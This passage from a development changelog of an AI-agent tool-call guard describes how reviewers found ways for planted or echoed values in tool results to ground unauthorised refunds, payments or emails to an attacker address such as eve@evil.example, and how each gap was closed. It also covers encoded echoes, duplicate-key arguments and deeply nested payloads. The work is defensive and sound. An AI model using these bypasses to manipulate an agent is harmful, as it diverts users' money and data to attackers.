  without asking → `Guard(confirm="hold")` (default) lists them in `Screened.confirm` and answers them with a "held"
  tool message, so a host that runs only `allowed` never runs them; the host asks the user outside the LLM's
  conversation, which is what made blocking them loop before. `confirm="allow"` keeps the old behaviour for agents
  whose own policy asks first. `GuardedToolNode` raises LangGraph's `interrupt()` for held calls before running any
  tool (the node re-runs from the start on resume) and runs only the calls the resume value approves; it lets
  LangGraph's own control-flow exceptions (`GraphBubbleUp`, an `interrupt()` inside a tool) through instead of
  answering them as tool errors.
- `looks_failed` read no error flag, so an MCP `CallToolResult` with `isError: true` (JSON text or an object,
  `is_error` too, `content: []` included) from a trusted lookup vouched for the id the LLM had looked up, and `Guard`
  allowed a refund to it (property test `test_an_mcp_error_result_of_a_trusted_lookup_does_not_vouch`). A second
  review found the same with many neighbours: AWS Lambda's `{"errorMessage", "errorType"}`, `errorCode`,
  `{"status": "ERROR", "description": …}`, `{"found": false}`, `{"exists": false}`, `{"code": 404}`, `{"status":
  "not-found"}`, `{"results": [], "total": 0}`, `{"order_id": X, "order": null}`, an API Gateway `body` of JSON
  text, `{"result": "Error: …"}`, a Bedrock `toolResult` with `status: "error"`, content blocks beside one more key,
  a list of error strings, a batch with one failed item, "[ERROR] …", "No results.", "There is no order with id X.",
  "Request failed with status code 404", and failure prose pushed past a 200-character window by the echoed id.
  Enumerating failure shapes alone cannot close this: any shape not on the list restores the hole. → Two rules:
  - **A lookup's arguments vouch only for what its result confirms** (`router._confirmed_arguments`). They are the
    LLM's own choice: before, every argument leaf of a vouching trusted call was a grounding source, so an argument
    the lookup ignored (`get_order_details(order_id="#W6390527", fields="gift_card_8765432")`, or an undeclared
    `unused=…`, which reaches a read unchecked) grounded a refund to it while the lookup succeeded with the real
    order. A structured result now vouches through its own fields only (the id it holds); a text result (a string
    that is no JSON, or content-block text without `structuredContent`) vouches for the strings of the arguments the
    tool declares that it names ("Order #W6390527: 2 items, delivered"); numbers never (second review (a)). A result
    that does not hold or name the id it was asked for confirms nothing: `{"status": "delivered"}` for
    `order_id="gift_card_8765432"` no longer grounds that id (the test that said it did is reversed). Only
    `Router.check`'s field grounding read a lookup's arguments, so `decide` is unchanged by this rule. *(Superseded
    for text results and echoes: "Lookup arguments vouch only through a record" below. `_confirmed_arguments` is
    gone.)*
  - **`looks_failed(content, arguments)` reads every failure shape found**, with field names compared without case
    or separators (`errorMessage` = `error_message`) and status words likewise (`NOT_FOUND` = `not-found`):
    - an error field with a value (`error`, `errors`, `errorMessage`, `errorType`, `errorCode`, `exception`,
      `fault`, …; `null`, `false`, `0` or empty is none), an error flag true (`isError`, `is_error`, `failed`, also as
      text, `1` or `1.0`), a success flag false (`ok`, `success`, `found`, `exists`, `valid`, also as text or `0`);
    - an HTTP 4xx/5xx under `status`, `statusCode`, `http_code`, `responseCode` (a bare `code` only as a number);
    - a failure status word (`error`, `failed`, `not_found`, `invalid`, …) under `status`, `statusCode`, `state` or
      `outcome`, when nothing but an envelope, JSend's `data`, the echoed arguments or message fields surround it, or
      a message, reason, description or title reads like a failure. A status beside the record's own fields stays
      the record's state: `{"payment_id": "p1", "status": "failed", "reason": "card declined"}` and the same with
      `message` both still vouch (they disagreed before);
    - found nothing: only empty values, only message fields, a count of 0, or only the values the lookup was called
      with echoed back (`{"order_id": X}`, `{"query": X, "results": []}`). Search-envelope keys (counts, paging, the
      query) and call-envelope keys (`requestId`, `toolUseId`, `annotations`, `headers`, …) are no finding;
    - envelopes are looked through: content blocks wherever they sit (MCP's typed blocks, Bedrock's `{"text"}`/
      `{"json"}`, an embedded resource's text), whatever keys sit beside them, a failing block or `structuredContent`
      failing the result; a JSON-RPC `result` (with or without `jsonrpc`); a lone payload beside envelope keys,
      including a string under `result`, `output`, `body`, `data`, … (JSON text parsed); JSON text inside JSON text;
    - a list fails when every item fails (strings included) or when any item carries an explicit error: a batch with
      a failed lookup vouches for nothing (`[{"order_id": "#W1"}, {"error": "x"}]` was ok; it now fails);
    - text fails when it starts like an error behind quotes, a byte order mark, brackets or bullets ("[ERROR]", "ERR",
      "Error", "No results", "404 …", "500 Internal Server Error", …), carries a serialized `isError: true` (a Python
      `repr`), or says in its first sentence, or in any sentence naming a value the lookup was called with, that the
      lookup failed or found nothing ("could not be found", "There is no order with id X", "is invalid", "not in our
      records", "Request failed with status code 404", a few non-English "not found" phrases). The 200-character window
      is gone: it both missed failures pushed past it and stripped trust from a successful text whose prose said
      "the first delivery failed to reach the customer" in a sentence about something else (that text now vouches
      again, as on the base).
  `Observation.vouches` passes the call's arguments, so the rule is the same everywhere a trusted result gets
  `registry` (decide and check). Reading a result as failed when it was not only withholds trust: its values stay
  `tool_output`, and a write that needed them is blocked or asks. Failure prose and status words remain heuristics.
  *(Corrected by a later review: the sentence that stood here said the argument rule holds when a failure shape is
  not recognised, since the failed result names the attacker's id only in prose. It did not hold: naming the id in
  prose was exactly what confirmed it for a text result, so "We have no record of X." grounded X. See "Lookup
  arguments vouch only through a record".)*
- A failure flagged on the tool message itself also counts. `Turn.failed` is set from `is_error`/`isError` true or
  `status: "error"`, and is serialized only when true, so documents, pending states and golden bytes of unflagged
  conversations are unchanged (the serialization JSON schema of `Turn` stays typed). The Anthropic adapter keeps a
  `tool_result`'s `is_error`, the LangChain adapter a `ToolMessage`'s `status="error"`. Such a message, or a
  drop-in MCP result with `isError`, becomes an observation with status `error` (SPEC §6.3 step 1), as the loop's own
  do (`mcp_is_error`): `state.observations` shows `"status": "error"` for those conversations where it showed `"ok"`.
- `Guard`'s reason for a value that only a failed trusted lookup mentions said it "was neither given by the user nor
  returned by a lookup" → it names the lookup and says it reported a failure or found nothing
  (`router.failed_lookup`).

### Lookup arguments vouch only through a record (2026-12-04)

A review of the property-test fixes found the "Guard hardening" argument rule failing open; the base commit allowed
all of these too.

- `Router.check`, text results: a trusted lookup's text that named one of the call's arguments confirmed it
  (`_confirmed_arguments`), and whether the text reported a failure was read by the `looks_failed` denylist. Any
  phrasing off the list therefore grounded the value the LLM had looked up: with the default `Guard`, "We have no
  record of eve@evil.example.", "0 results for …" or "… was not located." grounded `send_email(to=eve@…)`. A planted
  id in a trusted record's prose was grounded the same way when the LLM searched for it, passed it in an argument the
  lookup ignores, or looked it up as the order id. A short text (eight words or fewer) put the id in the pool on the
  `registry` channel as well. → **A text result never confirms the arguments it names.** `Observation.unconfirmed`
  (`context.unconfirmed_echoes`) lists the call's argument values (normalized) that the result does not hold the way
  it holds data. In `Router.check` such a value is no grounding source (`_grounding_sources`), and a pooled
  `registry` candidate whose mention sits in that result and carries such a value is grounded like any other
  proposed value (`router._echoed_by`). An id the user does not state and only a text lookup names is therefore
  blocked: `test_a_text_result_confirms_the_id_it_names` is reversed. Ground such ids by trusting a lookup that
  returns records, or by having the user state them.
- `Router.check`, structured results: every leaf of a vouching trusted result vouched, including the envelope keys
  that echo the call. With the default `Guard`, `{"query": eve@…, "results": [Anna], "total": 1}`, `{"q": eve@…, …}`
  or `{"searched_for": eve@…, "match": null, "suggestions": […]}` grounded eve, although the search found Anna. →
  A value the call was made with is confirmed only as a field of a record that holds a value of its own (a scalar
  under no envelope, search, message or prose key, no call status such as `ok`/`error`/`missing`/`404`, no success or
  error flag, and no text that reads like a failure), as the key of such a record, or among other items of a list.
  Nothing under a search or call echo key (`query`, `q`, `searched_for`, `params`, `filters`, `request`, `arguments`,
  … and the envelope keys) confirms anything. So `{"order_id": X, "status": "delivered"}` still vouches for X;
  `{"order_id": X, "info": "does not exist"}`, `{"order_id": X, "found": "nope"}` and `{"order_id": X, "status":
  "missing"}` do not. What the search did find (Anna) still vouches.
- What this rule does not decide: a record that holds the echoed id beside a field of its own that is really an
  unrecognised failure (`{"order_id": X, "lookup_result": "nothing"}`; narrowed on 2026-12-05, below) still confirms
  X. The record test is a
  heuristic too, but a narrower one than failure prose: the tool must return the id as a field next to data that does
  not read as a failure. `looks_failed` is unchanged (so `decide`, the pools and the golden bytes are), and only
  `Router.check` reads `unconfirmed`. Known gap, not closed here: `decide` binds its own calls' arguments from
  candidates, but a lookup in its history whose argument came from elsewhere (a drafted `generated` value, a
  fallback LLM's call) still puts an echoed value on the `registry` channel through `extract.base.source_texts`.
  (Closed in "Echoed lookup arguments: two values of a record's own, base64, decide".)
- `Guard`'s reason for such a value names the lookup and says it "reported a failure, found nothing or only
  repeated the value it was called with" (`router.failed_lookup`).
- `Observation.vouches` ran `looks_failed` on every read, and `extract.base.source_texts` reads it once per leaf of
  a result, while `looks_failed` scans every item of a list: a trusted lookup of 1,000 records took 93 s in
  `Guard.check` (8.8 s on the base). → `vouches` and `unconfirmed` are computed once per `Observation` and kept in
  its `__dict__` beside the fields (equality, dumps and documents ignore them; a `model_copy` that replaces the
  content computes afresh). 1,000 records: 9 s again, the rest being extraction.
- §6.3 step 1, tool results nested too deeply: `json.loads` raises `RecursionError` past its limit (about 1,000
  levels on Python 3.11, 8,000 on 3.12), and only `ValueError` was caught, so one untrusted page of `[[[…]]]` crashed
  every later `Guard.check` of the conversation; JSON that parsed on 3.12 crashed the recursive walks after it. →
  JSON text that does not parse or nests deeper than `context.MAX_NESTING` (200) levels stays text, in
  `Context.all_observations` and in `looks_failed`.
- A tool call in the history whose arguments are no JSON object (`"[1]"`, `"null"`, `"5"`) made `all_observations`
  raise (an `Observation`'s arguments are a dict), so every later check crashed → its observation has no arguments,
  as for arguments that are no JSON. `Guard.check` refuses a proposed call whose arguments are no JSON object
  (`"the arguments of … are not a JSON object"`, no decision), a read included, instead of raising `TypeError`.

### Echoes inside longer arguments, unreadable arguments, deep content (2026-12-05)

A review of the rule above found it held only for arguments the LLM wrote as the bare value.

- `Router.check`: an echo was withheld only when it equalled a whole argument, so `get_order_details(order_id="order
  for X")` answered by "We have no record of X." (or `{"order_id": X, "info": "does not exist"}`, or a search
  `{"query": "to:X", "terms": {"to": X}, …}`) grounded a refund or an email to X, with both `Guard` defaults. → A value
  is the call's own when its normalized text is one of the call's values **or a word-bounded part of one**
  (`context._echoed`: `" X "` in `" order for X "`), and the result does not confirm it (`Observation.repeats`, which
  `_grounding_sources`, `_echoed_by` and `failed_lookup` read; `Observation.confirmed` lists what the result holds as
  data). The record test (`_own_data`, `_confirmed`) reads parts the same way. A record holding the value beside data
  of its own still confirms it, so `search_contacts(query="email anna.keller@…")` answered by Anna's record grounds
  her address.
- Fields that repeat the call ground nothing, whatever they hold, not only the exact echo: in `Router.check` no leaf
  or key under `query`, `q`, `params`, `parameters`, `filters`, `sort`, `searched_for`, `terms`, `request`, `input`,
  `args`, `criteria`, … (`context.search_echo_key`), nor under a key whose first word is `input`, `request`,
  `requested`, `searched` or `queried` (`input_order_id`, `requestOrderId`, `requested_at`; not `requester` or
  `requests`, and not a name run together such as `requestorderid`, which may be a record's), vouches, and a pooled
  candidate mentioned under one is not grounded by it. Counters and envelope keys (`total`, `count`, `timestamp`)
  still vouch for what is no echo: an order's `total` is data.
- The record test also reads as no data of a record's own: a status word under a key ending in `status` or `state`
  (`order_status: "not_found"`), a type tag (`object`, `type`, `kind`), a counter (a key ending in `count`, `total`,
  `hits`, `matches`) or the number 0, a flag as text (`"true"`, `"no"`), a date or timestamp, and text under a wrapper
  key (`result`, `response`, `lookup_result`). So `{"order_id": X, "lookup_result": "nothing"}`, listed above as a
  known gap, no longer confirms X. Still a gap: a record of the echoed id and one stray field that reads as data
  (`{"order_id": X, "region": "EU"}`) confirms it; no field-level test tells a stray field from a record's.
  (Narrowed in "Echoed lookup arguments: two values of a record's own, base64, decide": two values of its own.)
- An earlier call whose arguments did not read as an object (JSON that does not parse, `"[X]"`, nesting deeper than
  `MAX_NESTING`) had no arguments, so its result repeating X confirmed X, though a lenient host had run the call with
  it. → `Context.all_observations` keeps the words of such arguments (`Observation._call_echoes`, normalized; a
  private attribute, so documents and equality are unchanged) and they count as the call's values.
- `Guard.check`, proposed calls: arguments that do not parse were checked as `{}` and so allowed for a tool with no
  required argument, and `screen` handed back the raw call, which a lenient parser in the host reads with its
  ungrounded values. → They are refused as "not a JSON object", as are arguments (text or already parsed) nested
  deeper than `MAX_NESTING`. `None`, `""` or whitespace is still a call without arguments.
- Deep nesting: an earlier call's arguments of 1,200 levels (they parse on 3.12) crashed every blocked check
  (`failed_lookup` walked them), and so did tool content a host passed already parsed (a list or a mapping) past the
  recursion limit. → Such arguments are unreadable as above; such content is read as the text `context.TOO_DEEP`
  (an error text, so it vouches for nothing), in `Turn.from_message` and `all_observations`; a history call whose
  arguments were passed parsed and too deep keeps only their words.
- `Observation`'s memo was shared by its copies and keyed by `id()` of the content, which the interpreter reuses →
  each copy (`model_copy`, `copy.copy`, `copy.deepcopy`) starts an empty memo, keyed by name. Content changed in
  place after `vouches` was read is still not seen: an observation's `content` and `arguments` must not be mutated
  (the fields are frozen, their containers are not; `all_observations` builds observations afresh on every call).

### Echo forms, call shapes and the cost of matching (2026-12-05, fourth review)

- Cost: `_echoed` scanned every echo with a padded copy of each, per result leaf, per record field and per list
  item, so a lookup with 3,000 ids answered by 3,000 records took 20.6 s (0.7 s before the part rule). → The echoes
  are a `context._Echoes` set with a word index built once (the rarest word of a text locates the echoes that may
  hold it) and a memo per text; `Observation.repeats` is memoized per value, and failure prose is matched against
  the echoes only in a sentence that reads like a failure. 3,000 ids now take 1.4 s, a 200,000-word argument 0.5 s.
- A list held the echo beside any other scalar as data, so `{"results": [X, "unknown"]}`, `[X, "no such contact"]`,
  `[X, 0]`, `[X, "false"]` or `[X, "<timestamp>"]` confirmed X. → A list's other item counts only when it is data of
  its own by the record test (`context._own_value`, also no status word in a list), and a list of nothing but echoes
  and failure text fails (vouches for nothing).
- The record test missed neighbours of the rules above: epoch seconds or milliseconds (2000–2100), RFC 2822/1123
  dates and ISO times with a zone name are timestamps; a status saying the record is not there (`not_registered`,
  `unknown`, …), a flag `on`/`off`/`enabled`/`disabled`, a key ending in `score`, `rank`, `relevance`, `confidence`,
  `similarity`, `distance` or `probability`, and the domain of an echoed address are no data of a record's own. The
  search-echo keys add `filter`, `search`, `query_params`/`queryParams`, `searchParams`, `variables` (GraphQL) and
  `where`, and a key whose first word is `query`, `search` or `filter` repeats the call unless its second names
  results (`search_results` is data). `match` stays out: search tools return their hit under it.
- Encoded echoes: `_echo_norm` keeps `[a-z0-9@]`, so `email=eve%40evil.example`, `eve&#64;evil.example` or a
  fullwidth address echoed back decoded grounded the decoded address. → `_echo_texts` adds what a host may decode a
  string argument to (`unquote`, `unquote_plus`, `html.unescape`, NFKC, up to three layers) and the values of JSON
  text, for every reader (`repeats`, `confirmed`, `vouches`, `failed_lookup`). Base64 is not decoded (known gap).
- Numbers were compared as text: `get_fee(amount=5000)` answered by `{"amount": 5000.0}` or `"5,000.00"` made 5000
  a trusted number and the write ran without the C3 hold. → Each numeric argument (or money text) also echoes as
  `#<canonical decimal>` (`context._echo_keys`; `_number_key` and `_text_number` moved from `router` to `context`),
  matched only by a value of the same number.
- Call shapes: the history's calls were read only as `function.arguments`, so a LangChain `args`, a flat
  `arguments` or a `function.input` call had no echoes, and a tool message with no `tool_call_id`, or one no call
  has, had none either: its result vouched for whatever it repeated. → `context.call_arguments` reads a call the
  way `Guard._parts` reads a proposed one (both use it), the words of any other field of the call count as its
  echoes, and a tool message tied to no call vouches for nothing (`Observation._unlinked`): what it would only repeat
  is unknown.
- Tuples: `_nested_deeper` descended mappings and lists only, so a parsed tool content, an earlier call's arguments
  or a proposed LangChain `args` nested 3,000 tuples deep raised `RecursionError` (or a pydantic serialization error)
  instead of being refused or read as `TOO_DEEP`. → Tuples count as containers; a history call nested too deeply,
  in any shape, keeps only its words.
- Duplicate keys: Python keeps the last value of a repeated key and `Guard.screen` handed back the raw call, which a
  first-wins parser in the host runs with the other value. → `context.parse_arguments` refuses arguments with a
  duplicate key at any depth ("not a JSON object"); an earlier call with one counts as unread, all its words echoes.
- Relay through tool calls: `router._echoed` read only turn text, so a value the assistant named only in a lookup's
  arguments, then asked the user to confirm, was the user's once they typed it. → An assistant turn's tool-call
  arguments count as said by the assistant (`router._said`). A value only a tool result showed, which the user then
  typed, is still the user's (THREAT_MODEL A2). (Amended: it is held, "§3.8.5 a value only a tool result showed is
  held, not the user's".)

## Remaining safety and usability fixes (2026-12-03)

- §3.3.2 fail-safe tier: a tool whose name's first token is not in the verb table fell to `external`, which executes
  at C ≥ 0.80 although C is not calibrated. `issue_refund`, `process_payment`, `charge_card`, `execute_trade` and
  `approve_payment` all landed there; only `jevtools lint` warned. With the oracle (a perfect judge), an undeclared
  copy of the banking app's `pay_bill` renamed `process_payment` or `remit_bill` executed "Pay the Swisscom bill,
  89.90 from checking" (`tests/bench/test_app.py::test_an_undeclared_payment_tool_is_never_executed`). → Two changes,
  and SPEC §3.3.2 is amended where it prescribed the old rule (a sentence under rule 3, and rule 5):
  - **Critical words in the name.** Unless the leading verb is a read verb (reading a payment moves nothing), any
    name token in `infer.CRITICAL_CUES` makes the tool `critical`, reason `name token '<word>'`. The set is the
    critical row of `VERB_TIERS` (reused, not copied) plus money words (payment, payout, charge, trade, sell,
    withdraw, withdrawal, deposit, checkout, money, fund, the plural nouns) and destructive ones (purge, wipe, erase,
    terminate, truncate, cancel). A cue also outranks a write or external verb, so `create_payment`, `send_money`
    and `schedule_transfer` are critical; it is checked before the invitee rule. The handoff exception holds for the
    word `transfer` wherever it stands. Not cues: `order` (`get_order`, `update_order_status`, `set_sort_order`) and
    `invoice` (`create_invoice` bills, it moves no money; `pay_invoice` is critical by `pay`). An unknown verb with
    `order` (`place_order`) is critical by the fail-safe default anyway.
  - **The fail-safe default is `critical`**, not `external`: confirm-only (`execute = "never"`, `auto_execute`
    honoured only once certified, §11.4), the reason string unchanged (`fail-safe default (declare x-jev.risk)`), so
    lint still warns. Neither SPEC nor this file gave a reason for `external` beyond "fail-safe"; `external` is the
    only fallback that guarantees nothing, since its execute band is open. The cost is more confirmations and the
    critical probes (`rev` Choice, `present` gate, MIN_L_J) for undeclared tools, and in `Guard` every such call
    is held (below); declaring `x-jev.risk` removes it, and the BFCL/When2Call benches, the τ² bench's `calculate`
    and `think` (below) and the LangChain/Pydantic AI output tools declare `read`.
- Tier changes across the bundled catalogs (old vs new `infer_tier`, every tool compiled with its context's sources):
  the six app domains, the p2a catalog (all 270 declare `x-jev.risk`), the §13 demo world and every golden catalog are
  unchanged except inbox `cancel_event` and `reschedule_event`, both fail-safe `external` before (critical by
  `cancel` and by the default after). The inbox app now declares both `x-jev.risk: external` (an event change notifies
  its attendees; nothing is paid), as `jevtools lint` asked, so every recorded inbox result stays comparable. Oracle,
  before → after: `jevtools bench app` 99% → 99% (inbox 95%, the kept miss inbox-17); `--heldout` 100% → 100% (284);
  `--p2a` 83% → 83%, 4 wrong executions → 4 (no tier moved). Without the declaration the inbox ceiling was the same,
  with those cases confirmed instead of executed. Golden fixtures are unchanged. Names that move only under
  `--risk infer`: the 28 fail-safe BFCL/When2Call fixture names in `tests/bench/data` (`calculate_…`, `math.…`,
  `spotify.play`…). The τ² bench infers tiers; of its retail and airline tool names (not vendored here), `return_…`,
  `exchange_…`, `modify_…` (refunds or charges) become critical (fail-safe) and `cancel_…`
  critical by `cancel`, while `transfer_to_human_agents` stays external and `update_reservation_…` stays write. A
  live τ² run therefore confirms where it used to execute; its numbers before this date are not comparable.
  `tests/bench/test_tau2.py::test_check_grounds_a_list_argument_element_by_element` now scripts 0.99 answers, since
  MIN_L_J at 0.95 sits inside the hysteresis band of the 0.80 critical confirm threshold.
- §3.3.2, a money word next to a handoff: `transfer_funds_to_agent`, `transfer_money_to_support` and
  `transfer_payment_to_agent` returned `external` ("verb 'transfer' + handoff object") before the cue scan ran, so
  the banking `pay_bill` renamed either of the first two executed under the oracle (`P9.external.execute`), against
  the amended rule that only the handoff `transfer` itself is exempt. → The cue scan runs first and skips only the
  word `transfer` when a handoff object is present; the handoff gives `external` only when no other cue matches.
  `transfer_to_agent` and `transfer_call` stay external (`tests/unit/test_infer.py::test_a_money_word_outranks_a_handoff`,
  `tests/bench/test_app.py::test_an_undeclared_payment_tool_is_never_executed`). SPEC §3.3.2's cue sentence says so.
- §3.3.2 rule 2, `openWorldHint: true` decided the tier outright, so it lowered what the name says:
  `refund_payment`, `issue_refund`, `create_refund` and `pay_bill` with the annotation set MCP servers commonly emit
  for write tools (`readOnlyHint: false, destructiveHint: false, openWorldHint: true`) came out `external` and
  executed at C ≥ 0.80, and an unknown verb with the hint skipped the new critical fallback. The precedence predates
  the fail-safe change. → `openWorldHint` is a floor: the tier is the name's (rules 3-5: verb, cue, invitee rule,
  fail-safe default), raised to `external` when lower, reason `annotation openWorldHint` only when the hint raised it.
  `readOnlyHint` and `destructiveHint` still decide outright (an explicit declaration; amended for `readOnlyHint` in
  "§3.3.2 readOnlyHint never lowers the name's tier"). SPEC §3.3.2's annotation table is amended; `tests/unit/test_infer.py::test_open_world_hint_is_a_floor`. No bundled catalog carries the hint
  except the MCP test fixture's `list_issues` (also `readOnlyHint`); p2a's 270 raw tools carry no annotations.
- §3.3.2, compound names: a leading read verb exempted the whole name, so `get_or_create_payment`,
  `find_or_create_charge`, `fetch_and_delete_messages` and `read_and_purge_queue` were `read` (execute at 0.60,
  idempotent, passed unchecked by `Guard`). → A verb right after `and`, `or` or `then` (`infer.CONNECTORS`) counts
  too and the higher tier wins (`get_or_create_user` is write, `search_and_send_report` external,
  `fetch_and_delete_messages` critical by `delete`); and a read verb no longer exempts a name in which a cue follows
  a connector (`read_and_purge_queue` is critical by `purge`). A money noun the read verb is not joined to is still
  what is read (`get_payment_and_order` stays read). `update_and_delete_rows`' reason is now `verb 'delete'`. SPEC
  §3.3.2 gains one sentence; `tests/unit/test_infer.py::test_compound_names_take_their_strongest_verb`.
- §3.3.2 rule 5 / §3.4.2, the fail-safe tier narrowed text channels: with the default `critical`, every undeclared
  unknown-verb tool also took the critical allow-list on its content and cosmetic slots (user, registry, author).
  `Guard` then blocked a `comment_issue` body that quoted a trusted `read_build_log` result, or that the LLM wrote,
  with a false message ("neither given by the user nor returned by a lookup"); `Router.check(verify=False)` went
  `C2.check.grounded` → `C1.check.ungrounded`, and `decide` went clarify → `P3.safety.refuse`. The cost was more than
  "more confirmations". → Unknown risk keeps the critical thresholds (confirm-only) but not the critical text
  allow-lists: a tool whose tier is the fail-safe default (`infer.FAIL_SAFE_REASON`) gets the `external` allow-lists
  on content and cosmetic slots that are not quantities (`with_channels(..., text_tier=Tier.EXTERNAL)`); identity
  and quantity slots keep the critical ones, and a tool critical by its verb, a cue or a declaration keeps them
  everywhere. This is the pre-fail-safe channel behaviour for those slots; the text is shown on the confirmation the
  user must give anyway. SPEC §3.3.2 rule 5 says so. `Guard` holds such a call (`screened.confirm`) instead of
  blocking it, and a block for a text slot whose tier bars lookups now says that the tool accepts the slot "only as
  the user gave it" rather than claiming no lookup returned it (`tests/unit/test_guard.py`). Across the bundled
  catalogs (old vs new compile, tier, reason and every slot's channels) the only change is the MCP fixture's
  `comment_issue.body`; golden fixtures and the oracle benches are unchanged (app 99%, heldout 100% of 284, p2a 83%
  with 4 wrong executions, before and after).
- Guard and τ² costs of the fail-safe tier: an undeclared `calculate` or `tavily_search_results_json` is held for
  confirmation in `Guard` and becomes a LangGraph `interrupt()` in `GuardedToolNode`. That is the fail-safe working
  as intended (nothing says they are side-effect free) and is now said in README's Guard section and `guard.py`. The
  τ² bench declares its side-effect-free `calculate` and `think` `x-jev.risk: read` (`bench.tau2.declare_risks`,
  applied by `load_tools` and both τ² agents), as the BFCL bench declares its fixtures; the guard's τ² figures in
  README and `guard.py` (31 of 60) are marked as measured before this change. `tests/adapters/test_guard_langchain.py::
  test_a_tool_s_own_interrupt_pauses_the_graph` named its tool `ask_manager` (unknown verb, so now held before it
  ran); it is `notify_manager` (external, as `ask_manager` was), so it still tests that the tool's own interrupt
  propagates.
- `Router.check` grounding (no spec section; amends "What the guard diagnostic changed" and the `_quantity_key` entry
  of "Code review fixes (2026-11-19)"): a number under 1000, and any number under a quantity key (`amount`, `total`,
  `number_of_…`), was grounded without being looked for, "left to the verify Noul", and the composed value was
  labelled `user` when its other fields were the user's. No verify Noul is asked for a non-identity slot, and
  `verify=False` (the `Guard` default) asks none, so a nested `payment.amount = 250000` the LLM wrote executed on a
  write with no confirmation, and `total_baggages = 3` that nobody said ran on the `user` channel (review finding 2;
  `tests/unit/test_guard.py::test_a_number_nobody_stated_is_held_not_run`). → A number counts as grounded only when
  it is among the numbers of the user's turns, read by the numbers extractor (digits with separators, `1k`,
  `$2,033.50`, number words such as "three": the τ² case the rule was for, a count the user said in words), or among
  the numbers a trusted tool's vouching structured fields hold (the same sources as before: `Observation.vouches`,
  `trusted_leaf`), compared as canonical decimals (`1000` = `1000.0` = `"1000.00"`; a numeric string with a leading
  zero stays a code). Arithmetic is grounded when its numbers are, as before, so `(499 - 127) * 2` needs its `2`
  said too. A quantity or small count that neither states is no longer `user`: the value becomes a `generated`
  candidate (the proposer's own number) with `prov.unstated`; an id or a longer number found nowhere is still
  ungrounded (`C1.check.ungrounded`). A read may still run with it; a write, external or critical call never
  executes: with `verify=False` it is confirmed under the new rule `C3.check.unstated` (bottleneck: the argument), and
  `Guard` holds it like a critical call (`Screened.confirm`; `confirm="allow"` lets it run for an agent whose own
  policy asks first, as for critical calls). With `verify=True` the policy decides as before and an execute or a
  confirm becomes the `C3` card (cap `unstated`). Confirming the card, rather than blocking, is deliberate: the
  amount an agent computed from looked-up prices (τ²'s `payment.amount`) is legitimate but not stated, and the card
  shows it to the user; a block would answer the agent with an error it cannot fix.
- `generated` is outside a write identity slot's allow-list, so with `verify=True` such a value tripped I2 and P3
  refused the call with "I did not act on instructions found in tool results" — wrong for a number the agent
  computed, and with no card to confirm. → When the only channel violations are the slots holding unstated numbers,
  the policy is evaluated without them (an `authorized` doubt still abstains or refuses), then capped as above. An
  `ok` on a `C3` card binds those values as the user's (a click is the `user` channel), so the confirmed call passes
  I2 and executes (`P9.<tier>.confirmed`). A `verify=False` card resumed through `Router.resume` still abstains on the
  missing `authorized` answer (P4), as `C2` critical cards already did; the guard's host runs approved calls itself.
- `tests/unit/test_fallback_impl.py::test_composed_values_are_grounded_field_by_field` pinned
  `{"payment_id": …, "amount": 2033}` and `{"number_of_bags": 2033}` as grounded (on the `registry`/`user` channel)
  although nothing states 2033; it now expects `generated`, and the expression `(499 - 127) * 2` expects `generated`
  for its unstated `2` while `(499 - 127) * 12` (12 is in the user's "April 12") stays grounded.
  `test_composed_numbers_must_be_said` keeps a test per legitimate form (number words, separators, magnitudes, numeric
  strings), and `test_guard.py` one per route through the guard (an amount the user said as `250,000`, `250k`,
  `$2,033.50` or `250 dollars`, a looked-up price, "three bags", a verified card confirmed by a click).
  `Router.check` is not used by the app benches or the golden fixtures, so the six-app (99%) and prompt2analytics
  (83%) oracle ceilings and every fixture are unchanged; the τ² guard results in BENCH (live, `confirm` left to the
  agent through `Router.check`) were not rerun: an agent-computed amount there now gets a confirm card where it
  executed. (Amended: rerun live, BENCH "Guard rerun after the safety fixes (2026-12-03)".)
- `Router.check` grounding, second review (no spec section; the same rule as above). Four ways a number still
  grounded without being stated, each reproduced on the branch before the fix:
  (a) A trusted lookup's *arguments* vouched for numbers: the LLM called `search_flights(max_price=250000)` (or
  `list_reservations(limit=250000)`), and a booking with `payment.amount = 250000` then executed as `C2.check.grounded`
  on the `registry` channel, while 251000 was held. → Only a trusted tool's *results* vouch for numbers (their
  structured fields, numbers written as amounts such as `"$348"`, and numeric object keys: a profile keyed by item
  ids). Arguments still vouch for the strings and ids that resolved; a numeric id that only an argument holds is now
  ungrounded unless the user states it or a result echoes it.
  (b) The numbers extractor reads the leading digits of a code, so "reservation 4WQ150" stated 4, "Room 3B" 3, "at
  9:30" 9 and 30, "my 2nd reservation" 2, and `total_baggages = 4` executed on the `user` channel. Both routes
  carried it: the user-number set and the slot's own pool (a `numbers/*` candidate). → A number counts only when its
  span stands on its own: no letter or digit next to it and no `:`, `/`, `-` or `.` joining it to more digits (a code,
  an ordinal, a time, a date, a phone number, a range `5-10`, a ratio `50/50`). A pooled `numbers/*` candidate on the
  `user` channel whose number is not in that set is grounded again as a composed value (generated or ungrounded).
  The extractor itself is unchanged (it feeds `decide`'s pools and the golden fixtures); the filter is in
  `_grounding_sources` and `_check_flow` only.
  (c) A number of four or more digits that neither set holds fell through to the text match, so the user id
  `mia_li_3668` grounded `total_baggages = 3668` and `{"seats": 3668}` as the user's (this predates the branch). →
  A number is looked up among numbers only: unstated, it is `generated` when it is a quantity or a small count and
  ungrounded otherwise; the substring and date-form matches apply to strings only.
  (d) Zero and one stated with a determiner did not count, so every τ² booking where the customer said "no bags" held
  `total_baggages` and `nonfree_baggages`. → "no X", "without X", "n't … any X", "not any X" state 0, and "a X",
  "an X", "single X", "just one X" state 1, of the next one to three words; such a count grounds only a field named
  after one of those words (`total_baggages` from "bags", `insurance_count` from "insurance"), never an `amount` or a
  `total`, and not after a quantifier ("a few", "a couple", "no more", "an extra"). "a" and "no" occur in nearly
  every request, so a bare 0 or 1 is not grounded by them. "without luggage" for `total_baggages` stays held (the
  word does not name the field): a confirm card, not a block.
  Tests: `tests/unit/test_guard.py` (`test_a_number_the_llm_passed_to_a_trusted_lookup_is_not_vouched_for`,
  `test_digits_inside_codes_times_and_ordinals_are_not_stated_numbers`, `test_standalone_numbers_are_still_stated`,
  `test_a_count_read_from_a_code_a_time_or_an_ordinal_is_held`, `test_digits_inside_an_id_do_not_ground_a_number`,
  `test_no_bags_and_a_bag_state_zero_and_one`, `test_a_counted_word_grounds_only_a_field_that_names_it`).
- τ² guard harness (`bench/tau2_agent.py`), two consequences of the `C3` hold on the harness the BENCH guard results
